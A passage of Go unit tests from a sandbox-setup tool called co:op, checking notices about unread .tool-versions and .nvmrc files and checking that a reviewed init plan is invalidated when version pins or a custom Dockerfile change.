		{Headline: "Only some folders' .tool-versions files were checked", Reason: "co:op did not read 3 more .tool-versions files. The box installs every version the others name."},
		{Headline: "Only some folders' Node.js version files were checked", Reason: "co:op did not read 3 more .nvmrc or .node-version files. The others name no version the box lacks."},
	}
	if got := toolsBesideToolVersions(repo, folders, nil); !slices.Equal(got, want) {
		t.Errorf("notices = %+v, want %+v", got, want)
	}
	folders.ToolVersions, folders.NodeVersions = folders.ToolVersions[:200], folders.NodeVersions[:200]
	if got := toolsBesideToolVersions(repo, folders, nil); len(got) != 0 {
		t.Errorf("every file read: notices = %+v, want none", got)
	}
	writeSetupFile(t, repo, ".tool-versions", "golang 1.26.5\n")
	got := toolsBesideToolVersions(repo, folders, nil)
	if len(got) != 1 || strings.Count(got[0].Reason, "/.nvmrc 20`") != maxListed || !strings.HasSuffix(got[0].Reason, " co:op did not read 192 more .nvmrc or .node-version files.") || got[0].Action == "" {
		t.Errorf("too many to list: notices = %+v", got)
	}
}

func TestInitPlanReviewedSandbox(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	const pins = "golang 1.27.5\n"
	a, repo := planFixture{agent: "codex", files: map[string]string{"go.mod": "module x\n", ".tool-versions": pins}}.build(t)
	var preview initPlanJSON
	runInitJSON(t, a, []string{"--plan", "--json"}, &preview)
	if len(preview.SetupBuild) != 64 || preview.BuildTools != pins {
		t.Fatalf("missing setup review for generated files (%q)", preview.BuildTools)
	}
	writeSetupFile(t, repo, ".tool-versions", "golang 1.27.4\n")
	var stale initApplyJSON
	if runInitJSON(t, a, []string{"--apply", preview.Digest, "--json"}, &stale) == 0 || !stale.Stale || stale.Plan.SetupBuild == preview.SetupBuild {
		t.Fatal("changed pins still authorized")
	}
	writeSetupFile(t, repo, ".agent/Dockerfile", "FROM local\n")
	var custom initPlanJSON
	runInitJSON(t, a, []string{"--plan", "--json"}, &custom)
	if custom.SetupBuild != "" {
		t.Fatal("custom recipe approved implicitly")
	}
}
